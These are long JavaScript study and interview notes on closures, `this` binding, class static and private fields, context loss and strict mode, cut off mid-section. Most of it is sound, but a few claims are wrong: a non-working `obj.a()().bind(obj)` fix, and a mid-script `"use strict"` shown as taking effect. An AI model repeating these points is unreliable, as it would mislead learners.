**A:** Yes — closure = function + its environment.

---

## **19️⃣ One-Liner Memory**

> **“Functions carry their birthplace in memory — that’s the closure.”**

---




---

# ** `this` Binding Rules**

---

## **1️⃣ Core Principle**

`this` is **not bound by where a function is defined**,
but **by how it is called** — *with one exception*: **arrow functions**.

When a function is executed, the JavaScript engine determines `this` at runtime using **binding priority**.

---

## **2️⃣ Binding Priority (Highest → Lowest)**

| Priority | Rule                 | Example                                              | `this` value                                     |
| -------- | -------------------- | ---------------------------------------------------- | ------------------------------------------------ |
| 1️⃣      | **new binding**      | `new Foo()`                                          | New instance object                              |
| 2️⃣      | **Explicit binding** | `foo.call(obj)` / `foo.apply(obj)` / `foo.bind(obj)` | Explicit object                                  |
| 3️⃣      | **Implicit binding** | `obj.foo()`                                          | The object before the dot                        |
| 4️⃣      | **Default binding**  | `foo()`                                              | `globalThis` (non-strict) / `undefined` (strict) |
| 🚫       | **Arrow function**   | `()=>this`                                           | Lexically captured from outer scope              |

---

## **3️⃣ Rule 1 — new Binding (Highest Priority)**

When a function is called using `new`,
JS performs these hidden steps (in order):

1. A new empty object `{}` is created.
2. The function’s prototype is assigned to the new object.
3. The function runs with `this` bound to that new object.
4. Unless the function returns an object explicitly, the new object is returned.

```js
function Person(name) {
  this.name = name;
}

const p = new Person('Arjuna');
console.log(p.name); // 'Arjuna'
```

If the function returns a non-object, that return is ignored:

```js
function Test() {
  this.x = 10;
  return 5;
}
console.log(new Test()); // { x: 10 }
```

If the function returns an object explicitly, that replaces the constructed one:

```js
function Alt() {
  this.x = 10;
  return { y: 20 };
}
console.log(new Alt()); // { y: 20 }
```

> **new** overrides all other bindings — even `.bind()` or `.call()`.

---

## **4️⃣ Rule 2 — Explicit Binding**

You can manually bind `this` using:

* **`call(thisArg, ...args)`**
* **`apply(thisArg, [args])`**
* **`bind(thisArg)`** (returns a new permanently bound function)

```js
function greet() { console.log(this.name); }
const user = { name: 'Arjuna' };

greet.call(user); // 'Arjuna'
greet.apply(user); // 'Arjuna'

const bound = greet.bind(user);
bound(); // 'Arjuna'
```

**Binding rules:**

* `.call` / `.apply` invoke immediately.
* `.bind` returns a *new* function with permanently bound `this`.
* Rebinding a `.bind()`-ed function has **no effect**.
* `new` beats `.bind()` — the `this` inside still points to the new instance.

Example:

```js
function Foo(name) { this.name = name; }
const bound = Foo.bind({ name: 'bound' });
const obj = new bound('new');
console.log(obj.name); // 'new'
```

---

## **5️⃣ Rule 3 — Implicit Binding**

When a function is called as a **method of an object**,
`this` refers to the **object before the dot**.

```js
const obj = {
  name: 'Arjuna',
  show() { console.log(this.name); }
};

obj.show(); // 'Arjuna'
```

If a method is **extracted** from the object and called standalone, implicit binding is **lost**:

```js
const fn = obj.show;
fn(); // undefined in strict, globalThis in non-strict
```

---

### **Chained Calls**

Only the **last property before the call** determines `this`.

```js
const a = { name: 'A', b: { name: 'B', log() { console.log(this.name); } } };
a.b.log(); // 'B'
(a.b.log)(); // 'B'
const ref = a.b.log;
ref(); // undefined (strict) or window (non-strict)
```

---

## **6️⃣ Rule 4 — Default Binding**

If a function is called **standalone**, not attached to an object:

* In **non-strict mode:** `this = globalThis` (`window` in browsers, `global` in Node)
* In **strict mode:** `this = undefined`

```js
function show() {
  console.log(this);
}

show();        // globalThis (non-strict)
"use strict";
show();        // undefined (strict mode)
```

---

## **7️⃣ Arrow Functions — Lexical `this`**

Arrow functions **do not have their own `this`**.
They **capture `this` lexically** from the surrounding scope at definition time.

```js
const obj = {
  value: 42,
  normal: function () { console.log(this.value); },
  arrow: () => console.log(this.value)
};

obj.normal(); // 42
obj.arrow();  // undefined (this from outer/global scope)
```

`this` in arrow functions behaves as if it were **a free variable**, resolved like lexical variables.

---

### **Inside Methods**

```js
const user = {
  name: 'Arjuna',
  show: function () {
    const arrow = () => console.log(this.name);
    arrow();
  }
};
user.show(); // 'Arjuna'
```

* Arrow function inherits `this` from the `show` function.
* Works even in callbacks or asynchronous code.

---

### **Inside setTimeout / callbacks**

```js
function Timer() {
  this.seconds = 0;
  setInterval(() => this.seconds++, 1000); // arrow captures this
}
const t = new Timer();
```

If you had used a normal function, `this` would point to `globalThis`.

---

### **Arrow + bind = no effect**

```js
const arrow = () => console.log(this);
const bound = arrow.bind({ msg: 'Hi' });
bound(); // same as arrow — binding ignored
```

Because arrows already have a fixed lexical `this`, `.bind()` cannot override it.

---

### **Arrow + new = TypeError**

Arrow functions **cannot** be constructors:

```js
const A = () => {};
new A(); // TypeError: A is not a constructor
```

---

## **8️⃣ Strict Mode Differences**

| Mode       | Default `this` in standalone function | Example                                                            |
| ---------- | ------------------------------------- | ------------------------------------------------------------------ |
| Non-strict | `globalThis` (window/global)          | `function f(){console.log(this)}; f(); // window`                  |
| Strict     | `undefined`                           | `"use strict"; function f(){console.log(this)}; f(); // undefined` |

This prevents accidental global pollution.

---

## **9️⃣ `this` in Classes**

Classes use `this` similarly to constructor functions, but always in **strict mode**.

```js
class User {
  constructor(name) { this.name = name; }
  show() { console.log(this.name); }
}
const u = new User('Arjuna');
u.show(); // 'Arjuna'
```

Methods inside classes are non-lexical — they get `this` dynamically (like regular methods).
Arrow methods inside classes, however, **capture `this` lexically** from the class instance.

---

## **🔟 Comparison of All Bindings**

| Call Type   | Syntax                                            | `this` Binding             | Notes                |
| ----------- | ------------------------------------------------- | -------------------------- | -------------------- |
| Constructor | `new fn()`                                        | New instance               | Highest priority     |
| Explicit    | `fn.call(obj)` / `fn.apply(obj)` / `fn.bind(obj)` | Explicit `obj`             | `.bind()` permanent  |
| Implicit    | `obj.fn()`                                        | Object before dot          | Loses when detached  |
| Default     | `fn()`                                            | `globalThis` / `undefined` | Fallback rule        |
| Arrow       | `()=>{}`                                          | Lexical (outer)            | No rebinding allowed |

---

## **11️⃣ Precedence Hierarchy**

1. `new`
2. `bind` / `call` / `apply`
3. Object method call (implicit)
4. Default (global / undefined)
5. Arrow functions (always lexical, override all)

---

## **12️⃣ Practical Examples**

### **Example 1 — Losing Implicit Binding**

```js
const obj = {
  name: 'Arjuna',
  greet() { console.log(this.name); }
};

setTimeout(obj.greet, 0); // undefined
setTimeout(() => obj.greet(), 0); // 'Arjuna'
```

**Why?**
Passing `obj.greet` extracts the function reference — loses implicit binding.
Arrow function preserves context.

---

### **Example 2 — `bind` overrides implicit**

```js
const obj = {
  name: 'A',
  greet() { console.log(this.name); }
};
const other = { name: 'B' };

obj.greet.call(other); // 'B'
const bound = obj.greet.bind(other);
bound(); // 'B'
```

---

### **Example 3 — Arrow captures outer `this`**

```js
const outer = {
  name: 'Outer',
  inner: {
    name: 'Inner',
    fn: () => console.log(this.name)
  }
};
outer.inner.fn(); // 'undefined' (from global scope)
```

Arrow defined inside `outer.inner` literal → its outer scope is **global**, not `inner`.

---

## **13️⃣ Common Gotchas**

| Scenario                                              | Behavior                                                             |
| ----------------------------------------------------- | -------------------------------------------------------------------- |
| Arrow in object literal                               | Captures outer scope’s `this`, not the object’s.                     |
| Method extracted to variable                          | Loses `this`.                                                        |
| `bind` on arrow                                       | Useless — arrow’s `this` is fixed.                                   |
| Arrow as constructor                                  | TypeError.                                                           |
| Using `this` before `super()` in subclass constructor | ReferenceError.                                                      |
| Inside event listener                                 | In non-arrow callback, `this` = DOM element. In arrow, it’s lexical. |

---

## **14️⃣ Event Listener Example**

```js
button.addEventListener('click', function() {
  console.log(this); // button element
});

button.addEventListener('click', () => {
  console.log(this); // outer scope (usually window)
});
```

Arrow functions break event-context `this`.
Use normal function if you need the element reference.

---

## **15️⃣ Rapid-Fire Q/A**

**Q:** What’s the value of `this` inside an arrow assigned as `obj.fn = () => this.x`?
**A:** It’s from the **outer lexical scope**, not `obj`.

**Q:** Which has higher priority — `new` or `.bind()`?
**A:** `new` overrides `.bind()`.

**Q:** Can you use arrow functions as constructors?
**A:** No. Arrow functions have no `[[Construct]]` method.

**Q:** What’s `this` inside a normal function in strict mode?
**A:** `undefined`.

**Q:** What’s `this` inside a method passed as callback?
**A:** Lost; defaults to global/undefined unless bound.

**Q:** Why `.bind()` on an arrow doesn’t change `this`?
**A:** Arrow’s `this` is already lexically captured and immutable.

**Q:** How to ensure `this` works in event handlers?
**A:** Use normal functions, or pre-bind with `.bind(this)` in constructors.

---

## **16️⃣ Interview Answer (Concise)**

> “`this` depends on how a function is called.
> With `new` → new object,
> Explicit (`call/apply/bind`) → explicit object,
> Implicit → object before dot,
> Default → global/undefined.
> Arrow functions don’t have their own `this`; they inherit it lexically.”

---

## **17️⃣ Mnemonic Rule**

> **new > explicit > implicit > default**
> and **arrow ignores all** — it inherits.

---


 **Classes, Instances & Static Fields** 

# 1) Core Definitions

* **Class**: Syntactic sugar over prototypes. Produces a constructor function. Methods go on `Class.prototype`. Static members go on `Class` itself.
* **Instance**: Object created by `new Class()`. Own properties include public/ private fields initialized by the class definition.
* **Static field**: Property stored on the constructor (`Class.someField`), not on instances. Shared per constructor, inherited by subclasses as a separate copy per subclass.
* **Private field**: Starts with `#`. Enforced by the language. Not visible via reflection/`in` for normal keys; use `#name in obj`.
* **Static initialization block**: `static { ... }` runs once when the class is defined; can set up complex static state and access private static fields.

# 2) How It’s Laid Out in Memory

* **Instance methods** live on `Class.prototype` (one function shared by all instances).
* **Public instance fields** become own properties on each instance.
* **Private instance fields** are per-instance slots, not properties; they aren’t visible in property enumeration or reflection.
* **Static fields & static methods** are own properties on the constructor function object (the class).
* **Inheritance**: `SubClass.prototype` links to `SuperClass.prototype`. `SubClass.__proto__` links to `SuperClass` so static members are inherited.

# 3) Construction & Initialization Order

For a base class:

1. Allocate `this`.
2. Run field initializers in textual order.
3. Run the constructor body.

For a derived class:

1. You cannot use `this` before `super()`.
2. `super()` calls the base constructor (which runs its own field initializers).
3. After `super()`, run the derived class’s instance field initializers in textual order.
4. Run the derived constructor body.

Static:

* When the class definition is evaluated: define static fields and run static blocks in the order they appear, top to bottom.

# 4) Access Rules

* Instance method: `this` is the instance.
* Static method: `this` is the constructor (the class). Inside a static method, `this` refers to the most-derived constructor when inherited.
* Accessing static from instance: `this.constructor.someStatic`.
* Accessing instance from static: need an instance reference; static context has no `this`-instance.

# 5) Enumerability & Descriptors (defaults)

* Prototype methods: non-enumerable, writable, configurable.
* Static methods: non-enumerable on the constructor, writable, configurable.
* Public instance fields: enumerable, writable, configurable own properties on the instance.
* Static fields: enumerable, writable, configurable own properties on the constructor.
* Private fields: not properties; not enumerable; access only via `#name`.

# 6) Code Examples (clean, no comments)

## 6.1 Public vs Static vs Private

```js
class Counter {
  count = 0
  static total = 0
  #secret = 42

  constructor(step = 1) {
    this.step = step
    Counter.total++
  }

  inc() {
    this.count += this.step
    return this.count
  }

  getSecret() {
    return this.#secret
  }

  static getTotal() {
    return this.total
  }
}

const a = new Counter(2)
const b = new Counter(5)

a.inc()
b.inc()

Counter.total
a.total
```

## 6.2 Private Static & Static Block

```js
class Registry {
  static #map = new Map()
  static {
    Registry.#map.set("boot", Date.now())
  }
  static add(key, value) {
    Registry.#map.set(key, value)
  }
  static has(key) {
    return #map in Registry ? Registry.#map.has(key) : false
  }
  static get size() {
    return Registry.#map.size
  }
}
```

## 6.3 Inheritance & Static Shadowing

```js
class Base {
  static label = "base"
  name = "base-instance"
  who() { return this.name }
  static who() { return this.label }
}

class Sub extends Base {
  static label = "sub"
  name = "sub-instance"
}

Base.who()
Sub.who()
new Sub().who()
```

## 6.4 Accessing Static From Instance

```js
class WithStatic {
  static version = "1.0.0"
  version() { return this.constructor.version }
}
new WithStatic().version()
```

## 6.5 Method Binding Reality

```js
class Greeter {
  name = "x"
  greet() { return "hi " + this.name }
  greetBound = () => "hi " + this.name
}
const g = new Greeter()
const f1 = g.greet
const f2 = g.greetBound
try { f1() } catch (e) {}
f2()
```

## 6.6 `super` With Static and Instance

```js
class A {
  static id = "A"
  id = "a"
  who() { return this.id }
  static who() { return this.id }
}
class B extends A {
  static id = "B"
  id = "b"
  who() { return super.who() + "-B" }
  static who() { return super.who() + "-B" }
}
new B().who()
B.who()
```

## 6.7 Class Expressions & Names

```js
const C = class Named {
  static who() { return Named.name }
}
C.who()
```

## 6.8 TDZ Behavior

```js
try { new Foo() } catch(e) {}
class Foo {}
```

## 6.9 `#private in obj`

```js
class Secret {
  #k = 1
  hasK(o) { return #k in o }
}
const s = new Secret()
s.hasK(s)
s.hasK({})
```

# 7) Edge Cases & Gotchas

* Class declarations are in the TDZ. Using them before the declaration throws.
* Methods aren’t auto-bound. Extracting a method loses `this`. Use arrow fields or manual `bind`.
* Instance fields initialize per instance, after `super()` in derived classes.
* Static members are shared per constructor and inherited. Overriding a static in a subclass creates a new property on the subclass; it doesn’t change the parent.
* `this` in static methods is the receiver constructor. Calling `Base.who.call(Sub)` will set `this` to `Sub`.
* Private fields are not on the object’s own property map. `Object.keys`, `for...in`, `in` (for string keys), `JSON.stringify` won’t show them.
* `#private in obj` only works if the class scope declares that private name. It’s a lexical check, not dynamic reflection.
* Class fields defined as arrow functions become own properties per instance. Memory cost rises; prototype sharing is lost.
* Static initialization order matters. If you reference a static field before it’s defined later in the class, it’s `undefined`.
* Extending built-ins works, but be careful with species and internal slots for some types.
* `super` inside static method calls the parent constructor’s static method; inside instance method, it refers to the prototype chain.

# 8) Comparison Table

| Aspect                  | Instance Field  | Prototype Method         | Static Field     | Static Method         | Private Field              |
| ----------------------- | --------------- | ------------------------ | ---------------- | --------------------- | -------------------------- |
| Where stored            | On the instance | `Class.prototype`        | On constructor   | On constructor        | Internal slot per instance |
| Shared across instances | No              | Yes                      | Yes (per class)  | Yes (per class)       | No                         |
| Inherited by subclass   | N/A             | Yes via prototype        | Yes (shadowable) | Yes (shadowable)      | No (name is lexical)       |
| Enumerability           | Enumerable      | Non-enumerable           | Enumerable       | Non-enumerable        | Not enumerable             |
| Access                  | `obj.x`         | `obj.m()`                | `Class.x`        | `Class.m()`           | Only inside class via `#x` |
| Binding                 | N/A             | Loses `this` if detached | N/A              | `this` is constructor | N/A                        |
| Initialization time     | At construction | At class eval            | At class eval    | At class eval         | At construction            |

# 9) Performance Notes

* Prefer prototype methods for behavior to avoid per-instance function allocations.
* Use public instance fields for simple data. Heavy data in many instances increases memory.
* Static fields are perfect for caches, registries, counters, and single shared configuration per class or per subclass.
* Arrow-function instance methods trade convenience for memory/perf; use sparingly.

# 10) Design Patterns Leveraging Static

* Instance counting: increment in constructor, expose via static getter.
* Per-subclass registries: each subclass gets its own static Map because static fields are on that constructor.
* Factory: static `create()` returning instances with preset configs.
* Caching: static memo tables keyed by parameters, invalidated in static blocks if needed.

# 11) Rapid-Fire (Answer in 1–2 lines)

1. Static field location? On the constructor.
2. Do instances see static fields via `obj.x`? No.
3. Access static from instance? `this.constructor.x`.
4. Are prototype methods enumerable? No.
5. When do static blocks run? At class evaluation, once, in textual order.
6. Private field reflection via `Object.keys`? Not possible.
7. `#x in obj` meaning? Checks presence of that private slot in `obj`.
8. Must call `super()` before using `this` in derived constructors? Yes.
9. Are class declarations hoisted? They’re in TDZ; usable only after declaration is evaluated.
10. Do arrow methods on instances share one function? No, each instance gets its own copy.
11. Does overriding a static in subclass change base class static? No.
12. Where do instance methods live? `Class.prototype`.
13. Default enumerability of public instance fields? Enumerable.
14. `this` in static methods? The constructor called.
15. Can private statics be accessed from instances? No.

# 12) Interview Questions (Deeper)

* Explain prototype vs instance fields vs static fields with a memory sketch.
* Why might arrow methods in classes harm performance? When are they worth it?
* How does `super` resolve in static vs instance contexts?
* Show how to implement a per-subclass cache using static fields and inheritance.
* How would you detect if an object has a given private field?
* Describe initialization order in a derived class with interleaved fields and methods.
* How do you safely expose private state without getters leaking mutability?
* Compare static fields to module-level singletons for shared state.
* What breaks if you extract a class method into a variable? Fixes?
* Contrast JS classes with Java/C# in terms of field visibility and reflection.

# 13) Quick Diagrams

## 13.1 Object Graph

```
Sub ──[[Prototype]]──▶ Base ──[[Prototype]]──▶ Function.prototype
  │                         │
  ├─ static label           ├─ static label
  └─ static who()           └─ static who()

subInstance ──[[Prototype]]──▶ Sub.prototype ──[[Prototype]]──▶ Base.prototype
     │                                 │                         │
     ├─ name                            ├─ who()                  └─ who()
     └─ #private
```

## 13.2 Initialization Timeline (Derived)

```
evaluate class Base → static fields/blocks
evaluate class Sub  → static fields/blocks
new Sub()
  super() → Base constructor runs + Base fields
  Sub fields (textual order)
  Sub constructor body
```

# 14) Practical Recipes

## Instance counter with private static

```js
class User {
  static #count = 0
  constructor() { User.#count++ }
  static get count() { return User.#count }
}
```

## Per-subclass registry

```js
class BaseService {
  static handlers = new Map()
  static register(k, v) { this.handlers.set(k, v) }
}
class EmailService extends BaseService {}
class SmsService extends BaseService {}
EmailService.register("welcome", () => 1)
SmsService.register("otp", () => 2)
```

## Safe method extraction

```js
class X {
  name = "x"
  say = () => this.name
}
const x = new X()
const f = x.say
f()
```

# 15) Cheat Sheet

* Instance data: instance fields.
* Shared per-class: static fields.
* Behavior to share: prototype methods.
* Hide internals: `#private`.
* Need one-time class setup: static block.
* Access static from instance: `this.constructor.x`.
* Don’t touch `this` before `super()` in derived constructors.
* Don’t expect method auto-binding; decide between prototype method + `bind` vs arrow field.


# ⚔️ **Function Context Loss in JavaScript — The Complete “this” Pitfalls Deep Dive**

The keyword `this` is one of JavaScript’s most misunderstood concepts.
And **context loss** — when `this` no longer refers to what you expect — is one of the most common real-world bugs.

We’ll dissect how `this` works, how and *why* context is lost,
what happens inside functions, methods, callbacks, event handlers, destructuring, and how to fix them.

---

## 🧠 1. The Essence of `this`

`this` is **not lexically bound** (unlike variables).
Its value depends entirely on **how** a function is **called**, not where it’s written.

---

## ⚙️ 2. The 5 Binding Rules of `this`

| Rule                           | Example                                           | Value of `this`                               |
| ------------------------------ | ------------------------------------------------- | --------------------------------------------- |
| 1️⃣ **Default binding**        | `fn()`                                            | `undefined` (strict) or `global` (non-strict) |
| 2️⃣ **Implicit binding**       | `obj.fn()`                                        | `obj`                                         |
| 3️⃣ **Explicit binding**       | `fn.call(obj)` / `fn.apply(obj)` / `fn.bind(obj)` | Forced to `obj`                               |
| 4️⃣ **`new` binding**          | `new Fn()`                                        | New instance                                  |
| 5️⃣ **Arrow function binding** | `() => {}`                                        | Lexical (inherits outer `this`)               |

---

# 🧩 3. Context Loss — Definition

**Context loss** happens when a function that depends on `this`
is **called without its original binding context**.

Example:

```js
const user = {
  name: "Arjuna",
  greet() {
    console.log(`Hi, ${this.name}`)
  }
}

const greetFn = user.greet
greetFn() // ❌ "Hi, undefined"
```

✅ Inside `user.greet()`, `this === user`
❌ Inside `greetFn()`, `this === undefined` (strict mode)

---

# 🔸 4. Why Context Loss Happens

When you *extract*, *assign*, or *pass* a method as a callback,
you break the implicit link between the object and its method.

---

## ⚙️ 4.1 Method Extraction

```js
const obj = {
  x: 10,
  getX() { return this.x }
}

const getX = obj.getX
console.log(getX()) // ❌ undefined
```

Reason: The method is **no longer called via `obj.`**
→ loses implicit binding → `this` becomes undefined (in strict mode).

---

## ⚙️ 4.2 Callback Functions

### Example — in setTimeout

```js
const user = {
  name: "Arjuna",
  greet() {
    console.log(`Hi, ${this.name}`)
  }
}
setTimeout(user.greet, 0) // ❌ "Hi, undefined"
```

Reason: `setTimeout` calls `greet()` as a normal function → `this` lost.

✅ Fix:

```js
setTimeout(() => user.greet(), 0)
setTimeout(user.greet.bind(user), 0)
```

---

## ⚙️ 4.3 Destructuring Trap

```js
const user = {
  name: "Arjuna",
  greet() { console.log(`Hi ${this.name}`) }
}

const { greet } = user
greet() // ❌ undefined
```

You destructured the method → now `this` is lost.

✅ Fix:

```js
const { greet } = user
greet.call(user) // ✅ "Hi Arjuna"
```

---

## ⚙️ 4.4 Event Listeners

```js
const handler = {
  message: "Clicked!",
  handleClick() {
    console.log(this.message)
  }
}

document.body.addEventListener("click", handler.handleClick)
// ❌ this === element, not handler
```

✅ Fix:

```js
document.body.addEventListener("click", handler.handleClick.bind(handler))
```

---

## ⚙️ 4.5 Passing as Callback (e.g., Array methods)

```js
const logger = {
  prefix: ">>",
  log(item) {
    console.log(this.prefix, item)
  }
}

["a", "b"].forEach(logger.log) // ❌ undefined prefix
```

✅ Fix:

```js
["a", "b"].forEach(logger.log.bind(logger))
```

---

# 🔹 5. Function Binding Fixes

---

## ⚙️ 5.1 Using `.bind()`

`bind()` permanently locks `this` to the specified object.

```js
const greet = user.greet.bind(user)
setTimeout(greet, 0) // ✅ "Hi, Arjuna"
```

⚠️ `.bind()` returns a **new function** every time you call it.

---

## ⚙️ 5.2 Arrow Functions (Lexical Binding)

Arrow functions **capture** `this` from their enclosing scope at definition time.

```js
const user = {
  name: "Arjuna",
  greet: () => console.log(`Hi ${this.name}`)
}

user.greet() // ❌ "Hi undefined" (arrow uses global `this`)
```

⚠️ Arrow functions don’t get their own `this`.

✅ Use arrow only inside methods:

```js
const user = {
  name: "Arjuna",
  greetLater() {
    setTimeout(() => console.log(`Hi ${this.name}`), 1000)
  }
}
user.greetLater() // ✅ "Hi Arjuna"
```

---

## ⚙️ 5.3 Manual Binding with `call()` / `apply()`

```js
function greet() { console.log(this.name) }
const user = { name: "Arjuna" }

greet.call(user)  // ✅ "Arjuna"
greet.apply(user) // ✅ "Arjuna"
```

`.call()` and `.apply()` invoke immediately with explicit `this`.

---

## ⚙️ 5.4 Class Binding Trick

```js
class User {
  constructor(name) {
    this.name = name
    this.greet = this.greet.bind(this) // 🔒 binds context
  }
  greet() { console.log(`Hi ${this.name}`) }
}

const u = new User("Arjuna")
setTimeout(u.greet, 0) // ✅ "Hi Arjuna"
```

---

# 🔸 6. Default Binding — Global Context

```js
function show() {
  console.log(this)
}
show() // undefined (strict) or window (non-strict)
```

✅ In browsers (non-strict): `this === window`
✅ In Node: `this === global`

---

# 🔹 7. Arrow Functions & Lexical `this`

Arrow functions **don’t have their own `this`, `arguments`, or `super`**.
They inherit them from their **enclosing scope**.

---

### Example — Safe Inside Class/Method

```js
const obj = {
  count: 0,
  incLater() {
    setTimeout(() => {
      this.count++
      console.log(this.count)
    }, 1000)
  }
}
obj.incLater() // ✅ Works; arrow inherits obj's this
```

---

### Example — Wrong Place

```js
const obj = {
  name: "Arjuna",
  greet: () => console.log(this.name)
}
obj.greet() // ❌ undefined — arrow captures outer/global this
```

---

# 🔩 8. Function Context Inside Classes

Each class method works like a normal function, not bound automatically.

```js
class User {
  name = "Arjuna"
  greet() {
    console.log(this.name)
  }
}
const u = new User()
const fn = u.greet
fn() // ❌ undefined
```

✅ Fix:

```js
u.greet() // direct call
u.greet.bind(u)()
```

Or use class fields (arrow):

```js
class User {
  name = "Arjuna"
  greet = () => console.log(this.name)
}
const u = new User()
const fn = u.greet
fn() // ✅ "Arjuna"
```

---

# 🧩 9. Nested Functions — Classic Trap

```js
const obj = {
  val: 42,
  outer() {
    function inner() {
      console.log(this.val)
    }
    inner()
  }
}
obj.outer() // ❌ undefined
```

✅ Fix with arrow:

```js
outer() {
  const inner = () => console.log(this.val)
  inner()
}
```

✅ Or explicit bind:

```js
inner.call(this)
```

---

# ⚙️ 10. `this` Inside Event Handlers

| Type                  | `this` Value                              |
| --------------------- | ----------------------------------------- |
| DOM event (normal fn) | Element itself                            |
| DOM event (arrow fn)  | Lexical `this` (usually window or parent) |

```js
button.onclick = function() {
  console.log(this.id) // ✅ refers to button
}

button.onclick = () => {
  console.log(this.id) // ❌ undefined
}
```

---

# 🧠 11. Summary Table — When Context Loss Happens

| Situation        | Code                                     | Result             |
| ---------------- | ---------------------------------------- | ------------------ |
| Method extracted | `const f = obj.fn; f()`                  | ❌ `this` lost      |
| Callback passed  | `setTimeout(obj.fn)`                     | ❌ `this` lost      |
| Destructured     | `const { fn } = obj; fn()`               | ❌ `this` lost      |
| ForEach callback | `[1,2].forEach(obj.fn)`                  | ❌ `this` lost      |
| Event listener   | `elem.addEventListener("click", obj.fn)` | ❌ `this` = element |
| Arrow in method  | `greet: () => this.name`                 | ❌ global `this`    |

---

# ⚔️ 12. How to Fix Context Loss

| Fix                   | Description               | Example                       |
| --------------------- | ------------------------- | ----------------------------- |
| **`.bind()`**         | Permanently bind this     | `fn.bind(obj)`                |
| **Arrow function**    | Inherit from outer scope  | `setTimeout(() => this.fn())` |
| **Call/apply**        | Invoke with specific this | `fn.call(obj)`                |
| **Class field arrow** | Auto-lexical inside class | `method = () => {}`           |
| **Avoid extraction**  | Always call as `obj.fn()` | ✅ Keep context                |

---

# ⚙️ 13. Advanced Context Loss (Chained Calls)

```js
const obj = {
  a() {
    console.log(this)
    return function() {
      console.log(this)
    }
  }
}
obj.a()() // first = obj, second = undefined
```

✅ Fix:

```js
obj.a()().bind(obj)
```

or arrow function inside:

```js
a() {
  return () => console.log(this)
}
```

---

# 🧠 14. Real-World Example — React & Context Loss

```jsx
class Counter extends React.Component {
  count = 0

  handleClick() {
    this.count++
    console.log(this.count)
  }

  render() {
    return <button onClick={this.handleClick}>+</button>
  }
}
```

❌ Fails — `this` is undefined inside `handleClick`.

✅ Fix with arrow field:

```jsx
handleClick = () => {
  this.count++
  console.log(this.count)
}
```

Or bind manually:

```jsx
<button onClick={this.handleClick.bind(this)}>+</button>
```

---

# 🧩 15. Summary — 6 Context Loss Patterns

| Pattern                     | Root Cause                 | Fix                    |
| --------------------------- | -------------------------- | ---------------------- |
| **Extracted method**        | Function called standalone | `.bind()` or arrow     |
| **Callback passed**         | Called later by another fn | Bind or wrap in arrow  |
| **Destructuring**           | Loses call context         | Call via obj           |
| **Nested fn**               | Inner fn default binding   | Arrow or `.call(this)` |
| **Event listener**          | `this` = DOM element       | `.bind()`              |
| **Arrow in object literal** | Lexical from global        | Use method syntax      |

---

# 🧠 16. Rapid Fire (Interview Mode)

1. What determines `this`? → How the function is *called*
2. What’s context loss? → When method loses its `this` binding
3. Arrow function `this`? → Lexically inherited from outer scope
4. Difference between `call()` and `bind()`?
   → `call()` invokes immediately, `bind()` returns new fn
5. `this` inside `setTimeout()`? → `undefined`
6. How to fix? → Arrow or `.bind()`
7. `this` in event listener? → Bound to element
8. `this` in class method passed to callback? → Lost unless bound
9. Why `user.greet.bind(user)` works? → Locks `this` permanently
10. Is `this` dynamic? → Yes, except in arrow functions

---

# ⚡ Final Takeaway

✅ **Context loss** happens whenever a method/function relying on `this`
is called without its owning object.

✅ `this` is **dynamic** — depends on **call site**, not declaration.

✅ Common fixes:

* `.bind(this)`
* Arrow functions
* Calling directly via `obj.method()`
* Class field syntax for React or OOP

---

**Rule of thumb:**

> ❗ “If you see `this` inside a callback, you’re probably losing context.”

---




---

# ** Strict Mode (`"use strict"`)**

---

## **1️⃣ What Is Strict Mode?**

**Strict Mode** is a restricted version of JavaScript that enforces *cleaner, safer, and more predictable behavior*.
It eliminates silent errors, changes some bad defaults, and prevents unsafe actions.

It was introduced in **ES5 (2009)**.

---

## **2️⃣ How to Enable It**

### **Globally (whole script)**

```js
"use strict";
x = 10; // ❌ ReferenceError
```

Must be **the first statement** in a script or module.

### **Locally (inside a function)**

```js
function demo() {
  "use strict";
  y = 20; // ❌ ReferenceError
}
```

✅ Works only for that function’s scope.

---

## **3️⃣ Why Strict Mode Exists**

| Problem (Before ES5)                | Strict Mode Fix    |
| ----------------------------------- | ------------------ |
| Silent variable creation (`x = 10`) | Throws error       |
| Accidental `this = window`          | `this = undefined` |
| Duplicate parameters allowed        | Throws error       |
| Modifying read-only properties      | Throws error       |
| Reserved keywords usable            | Throws error       |
| Octal literals allowed              | Disallowed         |

---

## **4️⃣ Common Violations**

Here’s what breaks **immediately** when you enable `"use strict"`.

### ❌ 1. Undeclared variables

```js
"use strict";
x = 10; // ❌ ReferenceError
```

✅ Must explicitly declare with `let`, `const`, or `var`.

---

### ❌ 2. Assigning to read-only or non-writable property

```js
"use strict";
const obj = {};
Object.defineProperty(obj, "x", { value: 1, writable: false });
obj.x = 5; // ❌ TypeError
```

✅ In non-strict mode: silently ignored.

---

### ❌ 3. Duplicate parameter names

```js
"use strict";
function f(a, a) {} // ❌ SyntaxError
```

✅ Non-strict allows this (but ambiguous).

---

### ❌ 4. Assigning to non-extensible objects

```js
"use strict";
const obj = Object.preventExtensions({});
obj.newProp = 5; // ❌ TypeError
```

---

### ❌ 5. Deleting variables, functions, or arguments

```js
"use strict";
let x = 10;
delete x; // ❌ SyntaxError
```

✅ In non-strict mode, delete returns false silently.

---

### ❌ 6. Octal literals and escapes

```js
"use strict";
let num = 010; // ❌ SyntaxError
```

✅ Only `0o10` is allowed in ES6+.

---

### ❌ 7. Writing to `eval` or `arguments`

```js
"use strict";
eval = 10;        // ❌ SyntaxError
arguments = [];   // ❌ SyntaxError
```

✅ Both become reserved keywords.

---

### ❌ 8. Deleting plain identifiers

```js
"use strict";
delete something; // ❌ SyntaxError
```

✅ Only object properties can be deleted.

---

### ❌ 9. `with` statement banned

```js
"use strict";
with (obj) { x = 10; } // ❌ SyntaxError
```

✅ Strict mode forbids `with` entirely for predictability.

---

## **5️⃣ `this` Behavior Difference**

### 🔹 Non-strict:

```js
function show() {
  console.log(this);
}
show(); // → window (or globalThis)
```

### 🔹 Strict:

```js
"use strict";
function show() {
  console.log(this);
}
show(); // → undefined
```

✅ No more accidental global `this`.
Inside regular functions, `this` becomes `undefined` unless explicitly bound.

---

### Inside `call`, `apply`, or `bind`:

```js
"use strict";
function f() { console.log(this); }
f.call(null); // → null
```

✅ Strict mode doesn’t auto-convert `null` or `undefined` to global.

---

## **6️⃣ `eval()` Changes**

### 🔹 Non-strict:

```js
eval("var x = 10;");
console.log(x); // 10 (leaks into outer scope)
```

### 🔹 Strict:

```js
"use strict";
eval("var x = 10;");
console.log(x); // ❌ ReferenceError
```

✅ Variables inside `eval` stay **inside its own scope**.

---

## **7️⃣ `arguments` Object Changes**

Strict mode **decouples** parameter variables and `arguments` entries.

```js
